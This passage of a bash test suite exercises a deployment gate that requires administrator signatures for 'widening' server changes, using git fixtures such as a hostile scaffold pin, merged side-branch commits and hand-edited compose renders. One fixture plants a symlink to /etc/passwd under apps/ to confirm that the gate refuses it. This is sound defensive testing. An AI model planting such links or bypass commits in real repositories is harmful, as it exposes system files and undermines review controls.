HC="$(git -C "$HS" rev-parse HEAD)"
git -C "$SCAFFOLD_MIRROR" fetch -q "$HS" "main:refs/heads/hostile"
reset_to "$P0"
gitlink "$HC"
cp "$HS/server-files/backbar-server.yaml" "$W/backbar-server.yaml"
cp "$HS/server-files/apps/rota/backbar.yaml" "$W/apps/rota/backbar.yaml"
git -C "$W" rm -q apps/other/backbar-decisions.yaml
git -C "$W" add -A
Hh="$(mkc web hostile-pin)"; publish
expect widening "$P0" "$Hh" "a hostile MANIFEST in the new pin" --scaffold-git-dir "$SCAFFOLD_MIRROR"
# Through the gate, with the hostile commit made the scaffold's main so that the origin check passes:
# the origin check is not the defence here, root's MANIFEST is.
SCAFFOLD_SRC="$HS"
gate_case; echo "$P0" >"$ACCEPTED"; echo "$P0" >"$VERIFIED"
refused "a pin whose own MANIFEST widens the server" "$Hh"
SCAFFOLD_SRC="$T/s"
# Even root's own MANIFEST cannot make these paths travel.
cp /usr/local/lib/vps-scaffold/server-files-manifest "$T/manifest.keep"
printf 'exact backbar-server.yaml\nretired apps/other/backbar-decisions.yaml\nexact apps/rota/backbar.yaml\n' >/usr/local/lib/vps-scaffold/server-files-manifest
expect widening "$P0" "$Hh" "a MANIFEST that names forbidden paths" --scaffold-git-dir "$SCAFFOLD_MIRROR"
cp "$T/manifest.keep" /usr/local/lib/vps-scaffold/server-files-manifest
ok "a MANIFEST in the new pin does not choose what travels with it; backbar-server.yaml, apps/ and secrets/ never do"

# A real platform update through the gate: the pin is checked as written (ancestry, floor).
SCAFFOLD_MIRROR_KEEP="$SCAFFOLD_MIRROR"
gate_case; echo "$P0" >"$ACCEPTED"; echo "$P0" >"$VERIFIED"
reset_to "$P0"; gitlink "$S2"
put renovate.json5 '{ extends: ["github>backbar-dev/machine//renovate/server.json5#v2026.12.15"] }'
put .github/workflows/ci.yml "    uses: backbar-dev/machine/.github/workflows/server-ci.yml@$S2"
put scripts/setup.sh "shim 2"
Pg="$(mkc web platform-through-gate)"; publish
accepted "a platform update signed by web-flow" "$Pg"
# A pin that is on no main of the scaffold is not a platform update.
gate_case; echo "$P0" >"$ACCEPTED"; echo "$P0" >"$VERIFIED"
reset_to "$P0"; gitlink "$S3"
put scripts/setup.sh "shim side"
put .github/workflows/ci.yml "    uses: backbar-dev/machine/.github/workflows/server-ci.yml@$S3"
Pn="$(mkc web pin-off-main)"; publish
refused "a pin that is on no main branch of the scaffold" "$Pn"
ok "a platform update passes the gate only for a pin the scaffold check accepts"

# The approving commit must be on the tip's own first-parent history.
gate_case
git -C "$W" checkout -q -b draft "$B0"
put apps/rota/backbar-decisions.yaml "$(decisions ghcr.io/example/rota:1.4 1 postgres:16-alpine 2 'grants:
  email: { why: "tells a requester the request was answered" }
  outbound: { any: true, why: "draft" }')"
Sd="$(mkc admin draft-widening-never-approved)"
git -C "$W" checkout -q main; reset_to "$B0"
put apps/other/backbar-decisions.yaml "$(decisions ghcr.io/example/other:2.0 9)"
mkc web routine-on-main >/dev/null
git -C "$W" -c gpg.format=openpgp -c user.signingkey="$WEBFLOW" merge -q -S --no-ff -m "merge the draft" draft >/dev/null
Tm="$(git -C "$W" rev-parse HEAD)"; publish
refused "an administrator-signed commit from a merged side branch" "$Tm"
[[ -z "${TS_APPROVER:-}" ]] || fail "the side-branch commit $Sd was taken as the approver"
# Foreign, unrelated history signed by the administrator, merged with --allow-unrelated-histories.
gate_case; reset_to "$B0"
F="$T/f"; rm -rf "$F"; git init -q -b main "$F"
mkdir -p "$F/apps"; cp -r "$W/apps/rota" "$F/apps/"; printf 'backbar-server: 1\n# other\n' >"$F/backbar-server.yaml"
git -C "$F" add -A; git -C "$F" -c gpg.format=ssh -c user.signingkey="$T/admin" -c commit.gpgsign=true commit -q -m foreign
FS="$(git -C "$F" rev-parse HEAD)"
git -C "$W" fetch -q "$F" main:foreign
git -C "$W" -c gpg.format=openpgp -c user.signingkey="$WEBFLOW" merge -q -S --allow-unrelated-histories -X theirs -m merge-foreign foreign >/dev/null 2>&1 || true
git -C "$W" checkout -q "$FS" -- .
git -C "$W" add -A; git -C "$W" -c gpg.format=openpgp -c user.signingkey="$WEBFLOW" commit -q -S --amend --no-edit
Tf="$(git -C "$W" rev-parse HEAD)"; publish
refused "an administrator-signed commit from an unrelated history" "$Tf"
ok "an approving commit must be on the tip's own first-parent history"

# A missing comparison point, and a server with none.
gate_case; printf 'd%.0s' {1..40} >"$ACCEPTED"; echo >>"$ACCEPTED"
reset_to "$B0"
put apps/new/backbar-decisions.yaml "$(decisions ghcr.io/example/new:1.0 5)"; Wm="$(mkc web widening-missing-base)"; publish
refused "an accepted commit that the mirror does not hold" "$Wm"
gate_case; rm -f "$ACCEPTED" "$LAST_DEPLOYED"
refused "a server with no accepted commit and a tip that no administrator signed" "$Wm"
grep -q "vps-release trust" "$T/gate.err" || fail "the first-tip message does not say how to proceed"
gate_case; rm -f "$ACCEPTED" "$LAST_DEPLOYED"; reset_to "$B0"
accepted "a first tip that an administrator signed" "$B0"
ok "a missing comparison point holds the change, and an administrator-signed first tip is accepted"

# --- A routine change that carries its own render (round 22, I1) -------------------
# Machine commits each copy's rendered docker-compose.yml, which holds the
# digests. A digest change with its render is routine when the render is what
# the renderer at the accepted commit's scaffold pin makes of the tip's two
# files; anything else in the compose file is widening.
# The scaffold gains the renderer, the modules beside it and the schemas, on main.
mkdir -p "$S/scripts/server" "$S/spec/backbar-yaml/v1"
cp "$R"/scripts/server/*.py "$S/scripts/server/"
cp "$R"/spec/backbar-yaml/v1/*.json "$S/spec/backbar-yaml/v1/"
git -C "$S" add -A; git -C "$S" -c commit.gpgsign=false commit -q -m renderer
S4="$(git -C "$S" rev-parse HEAD)"
git -C "$S" push -q "$SCAFFOLD_MIRROR" "+main:refs/heads/main"
# The same scaffold with an edited renderer: a longer health-check interval.
git -C "$S" checkout -q -b renderer-edit
sed -i 's/"interval": "30s"/"interval": "31s"/' "$S/scripts/server/render-backbar-compose.py"
grep -q '"interval": "31s"' "$S/scripts/server/render-backbar-compose.py" || fail "the renderer edit did not apply"
git -C "$S" add -A; git -C "$S" -c commit.gpgsign=false commit -q -m renderer-edit
S5="$(git -C "$S" rev-parse HEAD)"
git -C "$S" push -q "$SCAFFOLD_MIRROR" "+renderer-edit:refs/heads/renderer-edit"
git -C "$S" checkout -q main
EDITED="$T/edited-renderer"; mkdir -p "$EDITED"
git -C "$S" archive "$S5" scripts/server spec | tar -x -C "$EDITED"

# The round's reproduction, cases/ob: an app with a database and a search service.
V="$T/v"; git init -q -b main "$V"
vput() { mkdir -p "$V/$(dirname "$1")"; printf '%s\n' "$2" >"$V/$1"; git -C "$V" add -- "$1"; }
vdecisions() {  # vdecisions APP_DIGEST_N: the ob decisions file with the app's digest
  printf '%s\n' "backbar-decisions: 1
image: ghcr.io/x/ob:main@sha256:$(sha64 "$1")
services: { search: getmeili/meilisearch:v1.10@sha256:$(sha64 7), db: postgres:16-alpine@sha256:$(sha64 8) }
grants:
  outbound: [{ host: api.example.com, why: x }]
  email: { why: x }"
}
# shellcheck disable=SC2016  # ${DB_PASSWORD} is the app's own setting, written as is.
vput apps/ob/backbar.yaml 'backbar: 1
name: ob
title: OB
site:
  health: { command: [CMD, /app/h] }
data: { class: none }
routes:
  - { path: /**, methods: [GET, POST], who: user }
outbound: [{ host: api.example.com, purpose: "x" }]
email: { purpose: "tell people" }
settings: [{ name: DB_PASSWORD, secret: true, required: true }]
services:
  - { name: poller, image: app, command: [/app/poll] }
  - name: search
    image: getmeili/meilisearch:v1.10
    storage: [{ path: /meili_data, kind: data }]
  - name: db
    image: postgres:16-alpine
    storage:
      - { path: PGDATA, kind: data, backup: postgres }
    environment: { POSTGRES_DB: obdb, POSTGRES_PASSWORD: "${DB_PASSWORD}" }'
# The data path is put in afterwards, so that the scaffold invariants check
# does not read it as a host path that a role writes.
sed -i "s#PGDATA#/var/lib/""postgresql/data#" "$V/apps/ob/backbar.yaml"; git -C "$V" add apps/ob/backbar.yaml
vput apps/ob/backbar-decisions.yaml "$(vdecisions 1)"
vput apps/rota/backbar-decisions.yaml "$(decisions ghcr.io/example/rota:1.4 1)"
printf '[submodule "scaffold"]\n\tpath = scaffold\n\turl = https://github.com/backbar-dev/machine\n' >"$V/.gitmodules"
git -C "$V" add .gitmodules
git -C "$V" update-index --add --cacheinfo "160000,$S4,scaffold"
render_with() {  # render_with SCAFFOLD_DIR: render ob with that scaffold's renderer and stage it
  python3 -I -B "$1/scripts/server/render-backbar-compose.py" --root "$V" ob >/dev/null || fail "the fixture's render failed"
  git -C "$V" add -A apps
}
vcommit() { git -C "$V" -c commit.gpgsign=false commit -q --allow-empty -m "$1"; git -C "$V" rev-parse HEAD; }
vsigned() { git -C "$V" -c gpg.format=openpgp -c user.signingkey="$WEBFLOW" -c commit.gpgsign=true commit -q -m "$1"; git -C "$V" rev-parse HEAD; }
vpublish() { git -C "$V" push -q "$MIRROR" "+main:refs/heads/v-main"; }
# The working tree holds no submodule checkout, so the pin is put back in the index after a reset.
vreset() { git -C "$V" reset -q --hard "$1"; git -C "$V" update-index --add --cacheinfo "160000,$(git -C "$V" rev-parse "$1:scaffold"),scaffold"; }
render_with "$R"
V0="$(vcommit ob-base)"; vpublish
grep -q "sha256:$(sha64 1)" "$V/apps/ob/docker-compose.yml" || fail "the fixture's render does not carry the app's digest"

# The digest change alone: routine for the classifier, but held for drift at the deploy.
vput apps/ob/backbar-decisions.yaml "$(vdecisions 2)"; V1="$(vcommit digest-only)"; vpublish
expect routine "$V0" "$V1" "a digest change without its render" "${SCAF[@]}"
# The digest change with its render, as CI and the deploy need it.
render_with "$R"; V2="$(vcommit digest-with-render)"; vpublish
[[ -n "$(git -C "$V" diff --name-only "$V1" "$V2" -- apps/ob/docker-compose.yml)" ]] || fail "the render did not change the compose file"
expect routine "$V0" "$V2" "a digest change with its render (cases/ob)" "${SCAF[@]}"
# Without root's mirror of the scaffold, the render cannot be shown.
expect widening "$V0" "$V2" "a digest change with its render, without the scaffold mirror"
ok "a digest change that carries its own render is routine, and only with root's mirror of the scaffold"

vw() {  # vw LABEL [ARGS]: the staged change, committed from V0, must be widening
  local c label="$1"; shift
  c="$(vcommit "$label")"; vpublish
  expect widening "$V0" "$c" "$label" "$@"
  vreset "$V0"
}
vreset "$V0"
# A one-character hand edit beside a correct digest change.
vput apps/ob/backbar-decisions.yaml "$(vdecisions 3)"; render_with "$R"
before="$(sha256sum <"$V/apps/ob/docker-compose.yml")"
sed -i '0,/mem_limit: \(.*\)$/s//mem_limit: \1 /' "$V/apps/ob/docker-compose.yml"; git -C "$V" add -A apps
[[ "$(sha256sum <"$V/apps/ob/docker-compose.yml")" != "$before" ]] || fail "the hand edit did not apply"
vw "a digest change with a one-character hand edit in the render" "${SCAF[@]}"
# A render by an edited renderer, with the pin unchanged: not the fresh render.
vput apps/ob/backbar-decisions.yaml "$(vdecisions 3)"; render_with "$EDITED"
grep -q 'interval: 31s' "$V/apps/ob/docker-compose.yml" || fail "the edited renderer's output is not in the render"
vw "a render made by another renderer" "${SCAF[@]}"
# The renderer edited in the same commit: the pin moves to the edited renderer,
# and the compose file is that renderer's output.
vput apps/ob/backbar-decisions.yaml "$(vdecisions 3)"; render_with "$EDITED"
git -C "$V" update-index --add --cacheinfo "160000,$S5,scaffold"
vw "a render changed by a renderer edit in the same commit" "${SCAF[@]}"
# The render of a copy whose decisions file does not change.
vput apps/ob/backbar-decisions.yaml "$(vdecisions 4)"; render_with "$R"
vput apps/ob/backbar-decisions.yaml "$(vdecisions 1)"
vw "a render changed in a copy whose decisions file does not change" "${SCAF[@]}"
vput apps/rota/backbar-decisions.yaml "$(decisions ghcr.io/example/rota:1.4 5)"
vput apps/ob/backbar-decisions.yaml "$(vdecisions 4)"; render_with "$R"
vput apps/ob/backbar-decisions.yaml "$(vdecisions 1)"
vw "a render in one copy beside a digest change in another" "${SCAF[@]}"
# The committed render cannot feed its own render: a new proxy subnet beside the digest change.
vput apps/ob/backbar-decisions.yaml "$(vdecisions 3)"; render_with "$R"
sed -i -E 's#10\.232\.[0-9]+\.#10.232.200.#g' "$V/apps/ob/docker-compose.yml"
git -C "$V" add -A apps; grep -q '10\.232\.200\.' "$V/apps/ob/docker-compose.yml" || fail "the subnet edit did not apply"
vw "a digest change whose render moves the copy's proxy subnet" "${SCAF[@]}"
# Another generated file beside the render, and a render that is a link.
vput apps/ob/backbar-decisions.yaml "$(vdecisions 3)"; render_with "$R"
printf '\n# extra\n' >>"$V/apps/ob/ob.caddy"; git -C "$V" add -A apps
vw "a digest change with its render and an edited route file" "${SCAF[@]}"
vput apps/ob/backbar-decisions.yaml "$(vdecisions 3)"; rm -f "$V/apps/ob/docker-compose.yml"
ln -s ../rota/backbar-decisions.yaml "$V/apps/ob/docker-compose.yml"; git -C "$V" add -A apps
vw "a render replaced by a link" "${SCAF[@]}"
# A link elsewhere under apps/, already in the accepted commit, means the render cannot be checked.
ln -s /etc/passwd "$V/apps/rota/notes"; git -C "$V" add -A apps; VL="$(vcommit link-in-base)"
vput apps/ob/backbar-decisions.yaml "$(vdecisions 3)"; render_with "$R"; VL1="$(vcommit link-then-render)"; vpublish
got="$(cls "$VL" "$VL1" "${SCAF[@]}")"
[[ "$got" == "widening the render cannot be checked (apps/rota/notes is not a regular file) at the commit last accepted" ]] || fail "a link under apps/: $got"
vreset "$V0"
# Review of #59, A1: the renderer change split across two web-flow merges. The
# pin move alone is a platform update; the next digest change, rendered by the
# new renderer, must not be routine, because the accepted commit's compose file
# is not that renderer's output.
vreset "$V0"
git -C "$V" update-index --add --cacheinfo "160000,$S5,scaffold"
Pa="$(vcommit pin-move-only)"; vpublish
expect platform-update "$V0" "$Pa" "A1: the pin move alone" "${SCAF[@]}"
vput apps/ob/backbar-decisions.yaml "$(vdecisions 7)"; render_with "$EDITED"
grep -q 'interval: 31s' "$V/apps/ob/docker-compose.yml" || fail "A1: the new renderer's output is not in the render"
Pb="$(vcommit digest-with-new-renderer)"; vpublish
expect widening "$Pa" "$Pb" "A1: a digest change rendered by the renderer the previous step moved to" "${SCAF[@]}"
expect widening "$V0" "$Pb" "A1: the same two steps as one range" "${SCAF[@]}"
# Once the administrator has signed the re-render, the next bump is routine again.
git -C "$V" reset -q --hard "$Pa"; git -C "$V" update-index --add --cacheinfo "160000,$S5,scaffold"
render_with "$EDITED"; Pc="$(vcommit signed-re-render)"
vput apps/ob/backbar-decisions.yaml "$(vdecisions 8)"; render_with "$EDITED"; Pd="$(vcommit digest-after-re-render)"; vpublish
expect routine "$Pc" "$Pd" "a digest change after the re-render at the new pin" "${SCAF[@]}"
vreset "$V0"
# A hand edit signed into the accepted commit earlier is not carried along by a routine bump.
printf '# signed by the administrator\n' >>"$V/apps/ob/docker-compose.yml"; git -C "$V" add -A apps
Ha="$(vcommit hand-edit-signed-earlier)"
vput apps/ob/backbar-decisions.yaml "$(vdecisions 9)"; render_with "$R"
printf '# signed by the administrator\n' >>"$V/apps/ob/docker-compose.yml"; git -C "$V" add -A apps
Hb="$(vcommit digest-keeping-the-hand-edit)"; vpublish
expect widening "$Ha" "$Hb" "a digest change whose accepted compose file was hand-edited" "${SCAF[@]}"
git -C "$V" reset -q --hard "$Ha"; git -C "$V" update-index --add --cacheinfo "160000,$S4,scaffold"
vput apps/ob/backbar-decisions.yaml "$(vdecisions 9)"; render_with "$R"
Hc="$(vcommit digest-dropping-the-hand-edit)"; vpublish
expect widening "$Ha" "$Hc" "a digest change that drops an accepted hand edit" "${SCAF[@]}"
vreset "$V0"
ok "a hand edit, another renderer, a renderer moved in the same commit, a render without its decisions change, a new subnet, a link, a renderer moved in an earlier step and an accepted hand edit are widening"

# Through the gate: a routine change with its render, signed by web-flow only,
# is accepted, and the same change with a hand edit is held.
TWO_SIGNATURE=1
vgate_case() { rm -f "$TWOSIG_TOLD"; : >"$T/notified"; echo "$V0" >"$ACCEPTED"; echo "$V0" >"$VERIFIED"; rm -f "$LAST_DEPLOYED"; }
vreset "$V0"; vput apps/ob/backbar-decisions.yaml "$(vdecisions 6)"; render_with "$R"
Vg="$(vsigned routine-render-web)"; vpublish
vgate_case; accepted "a routine change with its render, signed by web-flow" "$Vg"
vreset "$V0"; vput apps/ob/backbar-decisions.yaml "$(vdecisions 6)"; render_with "$R"
printf '# a comment\n' >>"$V/apps/ob/docker-compose.yml"; git -C "$V" add -A apps
Vh="$(vsigned hand-edited-render-web)"; vpublish
vgate_case; refused "a hand-edited render signed by web-flow" "$Vh"
ok "the gate accepts a routine change with its render under web-flow's signature, and holds a hand edit"

# The switch off: today's behaviour, and one line that says what the rule would have done.
TWO_SIGNATURE=0
gate_case
put apps/new/backbar-decisions.yaml "$(decisions ghcr.io/example/new:1.0 5)"; Wo="$(mkc web widening-switch-off)"; publish
gate "$Wo" prepare || fail "the rule is off, but the gate held a change"
[[ "$(wc -l <"$T/gate.err")" == 1 ]] || fail "the rule is off: wanted one log line, got $(wc -l <"$T/gate.err")"
grep -q "two-signature rule is off.*widening.*would be held" "$T/gate.err" || fail "the log line does not say what the rule would do: $(cat "$T/gate.err")"
[[ ! -s "$T/notified" ]] || fail "the rule is off, but the administrator was told"
gate_case
reset_to "$B0"
put apps/rota/backbar-decisions.yaml "$(decisions ghcr.io/example/rota:1.4 61 postgres:16-alpine 2 'grants:
  email: { why: "tells a requester the request was answered" }')"; Ro="$(mkc web routine-switch-off)"; publish
gate "$Ro" prepare || fail "the rule is off, but the gate held a routine change"
grep -q "is routine.*would be accepted" "$T/gate.err" || fail "the log line for a routine change is wrong: $(cat "$T/gate.err")"
gate "$Wo" check; [[ ! -s "$T/gate.err" ]] || fail "check-commit logged with the rule off"
# With the rule off, a pin move costs no scaffold fetch.
gate_case; echo "$P0" >"$ACCEPTED"; : >"$T/fetched"
scaffold_fetch() { echo fetch >>"$T/fetched"; }
gate "$Pg" prepare || fail "the rule is off, but the gate held a platform update"
[[ ! -s "$T/fetched" ]] || fail "the rule is off, but the gate fetched the scaffold"
ok "with the switch off the gate holds nothing, tells no one, and logs one line saying what the rule would have decided"

# The comparison point is the commit last deployed when nothing has been accepted yet.
TWO_SIGNATURE=1
gate_case; rm -f "$ACCEPTED"; echo "$B0" >"$LAST_DEPLOYED"
rc=0; gate "$Wo" || rc=$?; [[ "$rc" == 3 ]] || fail "with no accepted commit, the last deployed one was not the comparison point ($rc)"
ok "the comparison point is the commit last accepted, else the one last deployed"

# The whole of check-commit, through the signature gate, with the rule on.
gate_case; TWO_SIGNATURE=1
rc=0; ( do_check_commit "$Wd" ) 2>"$T/cc.err" || rc=$?
[[ "$rc" == 1 ]] || fail "check-commit exited $rc for a held change, wanted 1: $(cat "$T/cc.err")"
rc=0; ( do_check_commit "$Wd" ) 2>/dev/null || rc=$?
[[ "$rc" == 3 ]] || fail "check-commit exited $rc the second time, wanted 3"
( do_check_commit "$Ac" ) 2>"$T/cc.err" || fail "check-commit refused an approved change: $(cat "$T/cc.err")"
ok "check-commit holds a widening change that is unapproved, and passes an approved one"

# The scaffold's repository cannot be read: the check ends with 69, which holds
# nothing and tells no one, rather than calling the change a widening one.
rc=0
(
  # shellcheck disable=SC2329  # called by set_scaffold_args
  scaffold_fetch() { NET_FAILED=1; return 69; }
  set_scaffold_args "$P0" "$PS"
) || rc=$?
[[ "$rc" == 69 ]] || fail "a scaffold that cannot be read gave status $rc, not 69"
ok "a scaffold repository that cannot be read is no verdict on the change"

echo "all two-signature tests passed"
